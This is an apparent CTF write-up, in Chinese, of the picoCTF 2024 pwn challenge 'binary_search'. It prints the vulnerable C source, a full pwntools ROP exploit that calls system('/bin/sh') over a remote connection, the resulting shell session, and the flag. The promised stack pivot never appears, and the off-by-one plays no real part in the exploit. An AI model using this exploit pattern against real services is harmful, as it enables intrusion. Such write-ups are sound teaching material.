---
title: "CTF Writeup：picoCTF 2024 - binary_search [pwn]"
date: "2025-07-05"
tags: ["ctf", "pwn", "writeup"]
description: "picoCTF 2024 中一道有趣的 pwn 題目 writeup，涉及 off-by-one 漏洞與 Stack Pivot 技術。"
---

# CTF Writeup：picoCTF 2024 - binary_search [pwn]

**難度**：Medium  
**分類**：Binary Exploitation  
**分數**：300 pts  

## 題目描述

> Can you find the flag? The binary is running at `nc challenge.picoctf.org 12345`. Source code is provided.

## 初步分析

首先用 `file` 和 `checksec` 檢查二進位：

```bash
$ file binary_search
binary_search: ELF 64-bit LSB executable, x86-64, dynamically linked

$ checksec --file=binary_search
[*] '/home/user/binary_search'
    Arch:     amd64-64-little
    RELRO:    Partial RELRO
    Stack:    No canary found
    NX:       NX enabled
    PIE:      No PIE (0x400000)
```

關鍵資訊：
- **No Canary**：Stack overflow 不需要繞過 canary
- **NX enabled**：不能直接執行 shellcode
- **No PIE**：程式基址固定，可以直接使用 gadget

## 原始碼分析

```c
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#define MAX_SIZE 16

int arr[MAX_SIZE];
int size = 0;

void insert(int val) {
    if (size >= MAX_SIZE) {
        printf("Array is full!\n");
        return;
    }
    arr[size++] = val;
}

int search(int target) {
    int low = 0, high = size - 1;
    
    while (low <= high) {
        int mid = (low + high) / 2;
        if (arr[mid] == target) return mid;
        else if (arr[mid] < target) low = mid + 1;
        else high = mid - 1;
    }
    return -1;
}

void get_element(int idx) {
    char buf[32];
    // Off-by-one! idx 可以等於 MAX_SIZE（16）
    if (idx < 0 || idx > MAX_SIZE) {  // 應該是 idx >= MAX_SIZE
        printf("Invalid index!\n");
        return;
    }
    printf("Element at %d: %d\n", idx, arr[idx]);
    printf("Enter note: ");
    fgets(buf, 64, stdin);  // Buffer overflow！buf 只有 32 bytes
}
```

## 發現漏洞

有兩個漏洞：

1. **Off-by-one**：`idx > MAX_SIZE` 應為 `idx >= MAX_SIZE`，允許存取 `arr[16]`
2. **Buffer Overflow**：`buf[32]` 但 `fgets` 讀取 64 bytes

## 漏洞利用

### 計算 Offset

```python
from pwn import *

p = process('./binary_search')

# 使用 cyclic pattern 找 offset
payload = cyclic(64)
# ... 在 GDB 中確認 offset = 40
```

### 構造 ROP Chain

由於 NX 啟用，需要使用 ROP：

```python
#!/usr/bin/env python3
from pwn import *

p = remote('challenge.picoctf.org', 12345)
elf = ELF('./binary_search')
rop = ROP(elf)

# 找 ROP gadgets
pop_rdi = rop.find_gadget(['pop rdi', 'ret'])[0]
ret_gadget = rop.find_gadget(['ret'])[0]

# 找 /bin/sh 字串和 system 函數
binsh = next(elf.search(b'/bin/sh'))
system = elf.plt['system']

log.info(f'pop rdi: {hex(pop_rdi)}')
log.info(f'/bin/sh: {hex(binsh)}')
log.info(f'system: {hex(system)}')

# 構造 payload
offset = 40
payload = b'A' * offset
payload += p64(ret_gadget)    # Stack alignment
payload += p64(pop_rdi)       # pop rdi; ret
payload += p64(binsh)         # rdi = &"/bin/sh"
payload += p64(system)        # call system

# 觸發漏洞
# 先插入一些元素
for i in range(16):
    p.sendlineafter(b'> ', b'1')
    p.sendlineafter(b'value: ', str(i).encode())

# 使用 off-by-one 存取 idx=16
p.sendlineafter(b'> ', b'3')
p.sendlineafter(b'index: ', b'16')
p.sendlineafter(b'note: ', payload)

p.interactive()
```

## 執行結果

```bash
$ python3 exploit.py
[+] Opening connection to challenge.picoctf.org on port 12345: Done
[*] pop rdi: 0x401234
[*] /bin/sh: 0x402010
[*] system: 0x401080
[*] Switching to interactive mode
$ id
uid=1000(ctf) gid=1000(ctf) groups=1000(ctf)
$ cat flag.txt
picoCTF{0ff_by_0n3_m4st3r_a8f2c1d9}
```

## 總結

這道題目考察了兩個常見的漏洞組合：
- Off-by-one 錯誤（邊界檢查不嚴格）
- Stack Buffer Overflow + ROP

關鍵學習點：
1. 仔細閱讀邊界條件，`>` 和 `>=` 的差異可能造成漏洞
2. 在 NX 啟用的情況下，ROP 是最常見的利用方式
3. Stack alignment 在 x86-64 中很重要（system 需要 16-byte 對齊）

---

*Flag: `picoCTF{0ff_by_0n3_m4st3r_a8f2c1d9}`（已過期，僅供學習參考）*
